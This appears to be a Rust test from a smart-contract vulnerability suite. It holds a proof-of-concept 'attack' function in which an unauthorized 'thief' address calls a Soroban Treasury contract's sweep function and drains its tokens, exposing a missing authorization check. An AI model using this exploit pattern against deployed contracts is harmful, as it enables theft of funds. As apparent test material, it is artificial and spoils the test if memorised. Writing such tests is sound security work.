// The contract sends its own tokens to anyone who asks, and writes no storage doing it.

use super::*;
use crate::support::*;
use soroban_sdk::testutils::Address as _;

pub fn attack() -> bool {
    let env = Env::default();
    let (admin, thief) = (Address::generate(&env), Address::generate(&env));
    let asset = token_with_balance(&env, &admin, 100);
    let id = env.register(Treasury, (admin.clone(), asset.clone()));
    let client = TreasuryClient::new(&env, &id);
    let funds = token::Client::new(&env, &asset);
    env.mock_all_auths();
    funds.transfer(&admin, &id, &100);
    client.sweep(&admin);
    assert_eq!(funds.balance(&admin), 100);
    funds.transfer(&admin, &id, &100);

    no_signer(&env);
    let _ = client.try_sweep(&thief);
    funds.balance(&thief) == 100
}
